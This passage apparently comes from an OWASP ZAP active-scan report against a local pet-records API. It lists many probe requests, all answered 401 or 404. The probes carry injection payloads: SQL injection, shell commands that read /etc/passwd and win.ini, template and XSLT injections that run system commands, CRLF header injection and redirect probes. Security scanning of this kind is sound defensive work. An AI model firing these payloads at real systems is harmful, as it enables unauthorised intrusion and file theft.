  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any?\r\nSet-cookie: Tamper=77f9e323-b99a-42a7-a409-53183842844d")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any?\r\nSet-cookie: Tamper=77f9e323-b99a-42a7-a409-53183842844d\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any\nSet-cookie: Tamper=77f9e323-b99a-42a7-a409-53183842844d")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any\r\nSet-cookie: Tamper=77f9e323-b99a-42a7-a409-53183842844d")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("any\r\nSet-cookie: Tamper=77f9e323-b99a-42a7-a409-53183842844d\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("hcmWWhyGetmCEogiUwSZIbTJSZKyvjxVMdaLNyMjHXnRDcdKGlTRwXiNFxdGUaSTNAwORgiIpXwSTcQJrXlVMWcsaWBmunkKkBjswKBIyQCAjuyQkMkWoTSlgrRkLMUXUKcSNwQkfJonfqUNbEBCrmuSQNqxUuackYrEtSdUIPpJKGwoJopRXlENxCLHsuipsviOsDwbdZigxGxHZTdCXrCUqOnKdQPCQMweDkcEvwIPTlRwxuNiQYdikCfHKQmYCsHoHrdYkJsKTKoBJiQQBSVUTkoVrkmaMgGxgNCZxYonWdREPSQAGdBUXowEmQQfIrxZeQCDSgPcDUfIDVhsinAjVgspUQfAqhegodIQIjuleFLHwXxsPiScvjkVbRfCWTNimmbNNPITcwbkvViNgwHNsJnufvERCGNXiXPDnxZYuCFaVqKxiGVCGUKYXYPKkdRiCmlALuTsxamZEhNKpxMiPZDQCQgYnXBbYIGbUuuTkdFgyeXGbxWReAQXmVO)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://3274445843005029007%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://3274445843005029007.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("https://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("response.write(581,053*467,251)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj 3064*1927 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj#set($x=9700*5250)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj#{2704*3788}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj${7218*2046}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj<%=4924*3039%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj<p th:text=\"${2055*9663}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{#4618*3793}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{4515*5340}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{@8636*6479}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{@math key=\"4509\" method=\"multiply\" operand=\"8943\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{2025*3021}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{49120|add:69800}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{=2585*4602}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("zj{{print \"2906\" \"4122\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/custom-parameters/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/custom-parameters/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("5;URL='https://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("5;URL='https://3274445843005029007.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
